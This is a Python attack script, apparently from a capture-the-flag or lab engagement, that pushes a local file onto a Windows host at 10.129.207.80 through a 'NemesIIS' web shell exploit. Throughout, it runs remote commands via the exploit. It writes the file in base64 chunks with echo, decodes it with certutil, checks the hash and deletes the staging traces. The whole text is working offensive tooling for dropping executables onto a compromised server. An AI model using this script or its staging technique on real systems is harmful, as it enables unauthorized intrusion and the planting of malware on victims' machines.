#!/usr/bin/env python3
"""Upload a local file to DarkTrust through the NemesIIS web shell in base64 chunks."""
import argparse
import base64
import hashlib
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from nemesis_run import DarkTrustClient, DEFAULT_WINSXS, run_with_retries  # noqa: E402
import iis2shell  # noqa: E402


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("local")
    ap.add_argument("remote", help="e.g. C:\\Users\\Public\\tool.exe")
    ap.add_argument("--chunk", type=int, default=4000)
    ap.add_argument("--timeout", type=int, default=90)
    ap.add_argument("--retries", type=int, default=2)
    args = ap.parse_args()

    data = Path(args.local).read_bytes()
    b64 = base64.b64encode(data).decode("ascii")
    local_sha = hashlib.sha256(data).hexdigest()
    b64_remote = args.remote + ".b64"
    client = DarkTrustClient("10.129.207.80", 443, "DarkTrust", "DarkTrust", args.timeout)

    def run(cmd, label):
        nonce = "s%d" % int(time.time() * 1000000)
        dots = max(iis2shell.DOTS, 2 + len(iis2shell.head_segments(iis2shell.vb_lines("x"))) + 3)
        out, code, status, body, err = run_with_retries(
            client, DEFAULT_WINSXS, cmd, nonce, dots, args.retries
        )
        if out is None:
            raise RuntimeError(f"{label}: no exploit output (HTTP {status}, err={err})")
        if code != "0":
            print(f"[!] {label}: exit {code}: {out!r}", file=sys.stderr)
            raise RuntimeError(f"{label} failed")
        return out

    print(f"[*] staging {len(data)} bytes ({len(b64)} b64 chars) to {args.remote}")
    run(f'if exist "{b64_remote}" del /q "{b64_remote}"', "clean-b64")
    run(f'if exist "{args.remote}" del /q "{args.remote}"', "clean-target")

    chunks = [b64[i : i + args.chunk] for i in range(0, len(b64), args.chunk)]
    for idx, chunk in enumerate(chunks, 1):
        cmd = f'echo {chunk}>>{b64_remote}'
        run(cmd, f"chunk-{idx}")
        print(f"[*] chunk {idx}/{len(chunks)}", flush=True)

    run(f'certutil -decode "{b64_remote}" "{args.remote}"', "decode")
    out = run(f'certutil -hashfile "{args.remote}" SHA256', "verify")
    print(out)
    remote_sha = None
    for line in out.splitlines():
        line = line.strip().replace(" ", "").lower()
        if len(line) == 64 and all(c in "0123456789abcdef" for c in line):
            remote_sha = line
            break
    print(f"[*] local  SHA256: {local_sha}")
    print(f"[*] remote SHA256: {remote_sha}")
    if remote_sha != local_sha:
        print("[!] hash mismatch", file=sys.stderr)
        return 1
    run(f'if exist "{b64_remote}" del /q "{b64_remote}"', "clean-b64-after")
    print("[+] uploaded and verified")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
